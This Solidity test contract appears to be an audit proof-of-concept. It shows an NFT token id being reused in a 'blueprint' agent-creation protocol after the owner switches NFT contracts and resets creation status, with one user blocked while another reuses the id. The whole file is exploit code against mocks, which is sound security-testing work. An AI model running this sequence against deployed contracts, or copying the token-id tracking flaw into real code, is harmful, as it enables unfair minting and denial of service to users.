// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L05_r4 is ExhibitHarness {
    MockERC721 private oldNFT;
    MockERC721 private newNFT;

    address private constant ALICE = address(0xA11CE1);
    address private constant BOB = address(0xB0B);

    bytes32 private constant P1 = bytes32(uint256(1));
    bytes32 private constant P2 = bytes32(uint256(2));
    bytes32 private constant P3 = bytes32(uint256(3));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(BOB);
        _attacker(ALICE);
        _protocol(address(blueprint));

        oldNFT = new MockERC721();
        newNFT = new MockERC721();

        _aliceUsesOldNFT();
        _bobBlockedOnNewNFT();
        _ownerResetsAndSwitchesBack();
        _aliceReusesOldNFT();
    }

    function _aliceUsesOldNFT() private {
        blueprint.setNFTContractAddress(address(oldNFT));
        oldNFT.mint(ALICE, 4);

        vm.prank(ALICE);
        bytes32 req = blueprint.createAgentWithNFT(P1, "proposal", address(0), "url", 4);
        assertTrue(req != bytes32(0), "first create failed");
    }

    function _bobBlockedOnNewNFT() private {
        blueprint.setNFTContractAddress(address(newNFT));
        newNFT.mint(BOB, 4);

        vm.prank(BOB);
        vm.expectRevert(bytes("NFT token id already used"));
        blueprint.createAgentWithNFT(P2, "proposal", address(0), "url", 4);
    }

    function _ownerResetsAndSwitchesBack() private {
        blueprint.resetAgentCreationStatus(BOB, 4);
        blueprint.setNFTContractAddress(address(oldNFT));
    }

    function _aliceReusesOldNFT() private {
        vm.prank(ALICE);
        bytes32 req = blueprint.createAgentWithNFT(P3, "proposal2", address(0), "url2", 4);
        assertTrue(req != bytes32(0), "old NFT tokenId reuse did not succeed");
    }
}
